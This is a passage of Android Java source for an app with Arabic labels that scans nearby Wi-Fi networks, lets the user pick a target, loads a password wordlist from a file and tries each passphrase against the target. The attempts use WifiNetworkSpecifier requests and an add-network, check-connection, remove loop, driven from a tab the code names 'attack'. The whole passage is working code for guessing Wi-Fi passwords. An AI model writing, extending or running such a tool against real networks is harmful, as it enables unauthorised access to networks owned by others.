                    @SuppressWarnings("deprecation")
                    NetworkInfo ni = connManager.getNetworkInfo(ConnectivityManager.TYPE_WIFI);
                    if (ni != null && ni.isConnected()) {
                        android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                        if (wi != null && wi.getSSID() != null) {
                            String cur = wi.getSSID().replace("\"", "");
                            if (cur.equals(ssid)) { connected = true; break; }
                        }
                    }
                } catch (Exception ignored) {}
            }

            final boolean result = connected;
            wifiManager.removeNetwork(netId);
            wifiManager.reconnect();
            handler.post(() -> cb.onResult(result));
        }).start();
    }

    @SuppressWarnings("NewApi")
    private void trySpecifier(String ssid, String pass, PassCB cb) {
        if (Build.VERSION.SDK_INT < 29) return;
        if (activeCallback != null) {
            try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
            activeCallback = null;
        }

        WifiNetworkSpecifier spec = new WifiNetworkSpecifier.Builder()
                .setSsid(ssid).setWpa2Passphrase(pass).build();
        NetworkRequest req = new NetworkRequest.Builder()
                .addTransportType(NetworkCapabilities.TRANSPORT_WIFI)
                .setNetworkSpecifier(spec).build();

        final boolean[] done = {false};
        activeCallback = new ConnectivityManager.NetworkCallback() {
            @Override public void onAvailable(Network n) {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(true);
            }
            @Override public void onUnavailable() {
                if (done[0]) return; done[0] = true;
                try { connManager.unregisterNetworkCallback(this); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        };

        try { connManager.requestNetwork(req, activeCallback); }
        catch (Exception e) { cb.onResult(false); return; }

        handler.postDelayed(() -> {
            if (!done[0]) {
                done[0] = true;
                try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {}
                activeCallback = null; cb.onResult(false);
            }
        }, 4000);
    }

    // ═══════════════════════════════════════════════════════════
    //  SCAN — cards go directly into scanContent
    // ═══════════════════════════════════════════════════════════

    private void startScan() {
        if (!wifiManager.isWifiEnabled()) {
            scanStatus.setText("الواي فاي مطفي");
            scanStatus.setTextColor(RED);
            return;
        }
        scanStatus.setText("جاري البحث...");
        scanStatus.setTextColor(TXT_DIM);
        registerReceiver(new BroadcastReceiver() {
            @Override public void onReceive(Context ctx, Intent i) {
                try { unregisterReceiver(this); } catch (Exception ignored) {}
                runOnUiThread(() -> showNetworks());
            }
        }, new IntentFilter(WifiManager.SCAN_RESULTS_AVAILABLE_ACTION));
        if (!wifiManager.startScan()) handler.postDelayed(this::showNetworks, 500);
    }

    private void showNetworks() {
        List<ScanResult> results;
        try { results = wifiManager.getScanResults(); } catch (SecurityException e) { return; }

        java.util.Map<String, ScanResult> best = new java.util.LinkedHashMap<>();
        for (ScanResult r : results) {
            if (r.SSID == null || r.SSID.isEmpty()) continue;
            ScanResult ex = best.get(r.SSID);
            if (ex == null || r.level > ex.level) best.put(r.SSID, r);
        }
        List<ScanResult> filtered = new ArrayList<>(best.values());
        Collections.sort(filtered, (a, b) -> b.level - a.level);

        scanStatus.setText(filtered.size() + " شبكة");
        scanStatus.setTextColor(TXT_DIM);

        // remove old network cards from scanContent (everything after the fixed header items)
        while (scanContent.getChildCount() > networkCardStartIndex) {
            scanContent.removeViewAt(scanContent.getChildCount() - 1);
        }

        for (ScanResult r : filtered) {
            LinearLayout card = hStack();
            card.setBackground(roundRect(CARD, dp(12)));
            card.setPadding(dp(14), dp(13), dp(14), dp(13));
            card.setGravity(Gravity.CENTER_VERTICAL);
            card.setClickable(true);

            int bars = WifiManager.calculateSignalLevel(r.level, 5);
            TextView sig = label(sigBars(bars), 14, sigColor(bars), true);
            sig.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            LinearLayout.LayoutParams sigLp = wrapWrap(); sigLp.rightMargin = dp(12);
            card.addView(sig, sigLp);

            LinearLayout col = vStack();
            col.addView(label(r.SSID, 15, TXT, true), matchWrap());

            String sec = getSec(r);
            boolean isSel = r.SSID.equals(selectedSSID);
            String sub = sec + " · " + r.frequency + "MHz";
            if (isSel) sub += " · ◉";
            TextView detail = label(sub, 11, isSel ? GREEN : TXT_DIM, false);
            LinearLayout.LayoutParams dLp = matchWrap(); dLp.topMargin = dp(1);
            col.addView(detail, dLp);
            card.addView(col, new LinearLayout.LayoutParams(0, wrap(), 1f));

            if (isSel) card.addView(label("◉", 18, GREEN, true), wrapWrap());

            final ScanResult sr = r;
            card.setOnClickListener(v -> {
                selectedSSID = sr.SSID;
                selectedBSSID = sr.BSSID;
                targetLabel.setText(sr.SSID);
                targetLabel.setTextColor(TXT);
                showNetworks();
                Toast.makeText(this, sr.SSID, Toast.LENGTH_SHORT).show();
            });

            LinearLayout.LayoutParams cLp = matchWrap();
            cLp.bottomMargin = dp(6);
            cLp.leftMargin = dp(12);
            cLp.rightMargin = dp(12);
            scanContent.addView(card, cLp);
        }
    }

    private String sigBars(int l) { StringBuilder s = new StringBuilder(); for (int i = 0; i < 4; i++) s.append(i < l ? "█" : "░"); return s.toString(); }
    private int sigColor(int l) { return l >= 4 ? GREEN : l >= 3 ? ACCENT : l >= 2 ? ORANGE : RED; }
    private String getSec(ScanResult r) { String c = r.capabilities; return c.contains("WPA3") ? "WPA3" : c.contains("WPA2") ? "WPA2" : c.contains("WPA") ? "WPA" : c.contains("WEP") ? "WEP" : "Open"; }

    // ═══════════════════════════════════════════════════════════
    //  FILE PICKER
    // ═══════════════════════════════════════════════════════════

    private void pickFile() {
        Intent intent = new Intent(Intent.ACTION_OPEN_DOCUMENT);
        intent.addCategory(Intent.CATEGORY_OPENABLE);
        intent.setType("text/*");
        try { startActivityForResult(intent, FILE_PICK); }
        catch (Exception e) {
            Intent fb = new Intent(Intent.ACTION_GET_CONTENT); fb.setType("*/*");
            startActivityForResult(fb, FILE_PICK);
        }
    }

    @Override
    protected void onActivityResult(int req, int res, Intent data) {
        if (req == FILE_PICK && res == RESULT_OK && data != null && data.getData() != null)
            loadFileToEditor(data.getData());
    }

    private void loadFileToEditor(Uri uri) {
        try {
            InputStream is = getContentResolver().openInputStream(uri);
            BufferedReader reader = new BufferedReader(new InputStreamReader(is));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) { line = line.trim(); if (!line.isEmpty()) { if (sb.length() > 0) sb.append("\n"); sb.append(line); } }
            reader.close();
            String current = editorField.getText().toString();
            if (!current.trim().isEmpty() && !current.endsWith("\n")) current += "\n";
            editorField.setText(current + sb.toString());
            editorField.setSelection(editorField.getText().length());
            updateLineCount();
            String name = "file";
            try (Cursor c = getContentResolver().query(uri, null, null, null, null)) {
                if (c != null && c.moveToFirst()) { int idx = c.getColumnIndex(OpenableColumns.DISPLAY_NAME); if (idx >= 0) name = c.getString(idx); }
            }
            Toast.makeText(this, "تم: " + name, Toast.LENGTH_SHORT).show();
        } catch (Exception e) { Toast.makeText(this, "خطأ في الملف", Toast.LENGTH_SHORT).show(); }
    }

    // ═══════════════════════════════════════════════════════════
    //  BOTTOM NAV
    // ═══════════════════════════════════════════════════════════

    private LinearLayout buildBottomNav() {
        LinearLayout wrapper = vStack();
        View div = new View(this);
        div.setBackgroundColor(DIVIDER);
        LinearLayout.LayoutParams divLp = matchWrap(); divLp.height = dp(1);
        wrapper.addView(div, divLp);

        LinearLayout nav = hStack();
        nav.setBackgroundColor(SURFACE);
        nav.setGravity(Gravity.CENTER);
        nav.setPadding(0, dp(6), 0, dp(8));

        LinearLayout s = navItem("الشبكات");
        LinearLayout e = navItem("المحرر");
        LinearLayout a = navItem("الفحص");

        navScanLabel = (TextView) s.getChildAt(1);
        navEditorLabel = (TextView) e.getChildAt(1);
        navAttackLabel = (TextView) a.getChildAt(1);
        navScanDot = s.getChildAt(0);
        navEditorDot = e.getChildAt(0);
        navAttackDot = a.getChildAt(0);

        s.setOnClickListener(v -> switchTab(TAB_SCAN));
        e.setOnClickListener(v -> { if (!running) switchTab(TAB_EDITOR); });
        a.setOnClickListener(v -> switchTab(TAB_ATTACK));

        nav.addView(s, new LinearLayout.LayoutParams(0, wrap(), 1f));
        nav.addView(e, new LinearLayout.LayoutParams(0, wrap(), 1f));
        nav.addView(a, new LinearLayout.LayoutParams(0, wrap(), 1f));

        wrapper.addView(nav, matchWrap());
        updateNav();
        return wrapper;
    }

    private LinearLayout navItem(String text) {
        LinearLayout col = vStack();
        col.setGravity(Gravity.CENTER_HORIZONTAL);
        col.setPadding(0, dp(6), 0, dp(2));
        col.setClickable(true);
        View dot = new View(this);
        dot.setBackground(pill(ACCENT, dp(3)));
        col.addView(dot, lp(dp(5), dp(5)));
        TextView lbl = label(text, 11, TXT_DIM, true);
        lbl.setGravity(Gravity.CENTER);
        LinearLayout.LayoutParams lp = wrapWrap(); lp.topMargin = dp(3);
        col.addView(lbl, lp);
        return col;
    }

    private void switchTab(int tab) {
        if (running && tab != TAB_ATTACK) return;
        currentTab = tab;
        scanPage.setVisibility(tab == TAB_SCAN ? View.VISIBLE : View.GONE);
        editorPage.setVisibility(tab == TAB_EDITOR ? View.VISIBLE : View.GONE);
        attackPage.setVisibility(tab == TAB_ATTACK ? View.VISIBLE : View.GONE);
        updateNav();
    }

    private void updateNav() {
        navScanLabel.setTextColor(currentTab == TAB_SCAN ? TXT : TXT_DIM);
        navEditorLabel.setTextColor(currentTab == TAB_EDITOR ? TXT : TXT_DIM);
        navAttackLabel.setTextColor(currentTab == TAB_ATTACK ? TXT : TXT_DIM);
        navScanDot.setVisibility(currentTab == TAB_SCAN ? View.VISIBLE : View.INVISIBLE);
        navEditorDot.setVisibility(currentTab == TAB_EDITOR ? View.VISIBLE : View.INVISIBLE);
        navAttackDot.setVisibility(currentTab == TAB_ATTACK ? View.VISIBLE : View.INVISIBLE);
    }

    // ═══════════════════════════════════════════════════════════
    //  HELPERS
    // ═══════════════════════════════════════════════════════════

    private TextView label(String t, int sp, int c, boolean b) { TextView v = new TextView(this); v.setText(t); v.setTextSize(TypedValue.COMPLEX_UNIT_SP, sp); v.setTextColor(c); if (b) v.setTypeface(Typeface.DEFAULT_BOLD); return v; }
    private TextView chipBtn(String t, int tc, int bg) { TextView b = label(t, 12, tc, true); b.setPadding(dp(14), dp(6), dp(14), dp(6)); b.setBackground(pill(bg, dp(12))); b.setGravity(Gravity.CENTER); return b; }
    private LinearLayout vStack() { LinearLayout l = new LinearLayout(this); l.setOrientation(LinearLayout.VERTICAL); return l; }
    private LinearLayout hStack() { LinearLayout l = new LinearLayout(this); l.setOrientation(LinearLayout.HORIZONTAL); return l; }
    private GradientDrawable roundRect(int c, int r) { GradientDrawable d = new GradientDrawable(); d.setShape(GradientDrawable.RECTANGLE); d.setColor(c); d.setCornerRadius(r); return d; }
    private GradientDrawable pill(int c, int r) { return roundRect(c, r); }
    private int dp(int v) { return (int) TypedValue.applyDimension(TypedValue.COMPLEX_UNIT_DIP, v, getResources().getDisplayMetrics()); }
    private int match() { return ViewGroup.LayoutParams.MATCH_PARENT; }
    private int wrap() { return ViewGroup.LayoutParams.WRAP_CONTENT; }
    private LinearLayout.LayoutParams matchWrap() { return new LinearLayout.LayoutParams(match(), wrap()); }
    private LinearLayout.LayoutParams wrapWrap() { return new LinearLayout.LayoutParams(wrap(), wrap()); }
    private LinearLayout.LayoutParams lp(int w, int h) { return new LinearLayout.LayoutParams(w, h); }
    private FrameLayout.LayoutParams frameFill() { return new FrameLayout.LayoutParams(match(), match()); }

    @Override protected void onDestroy() { super.onDestroy(); stopRequested = true; if (activeCallback != null) try { connManager.unregisterNetworkCallback(activeCallback); } catch (Exception e) {} }
}
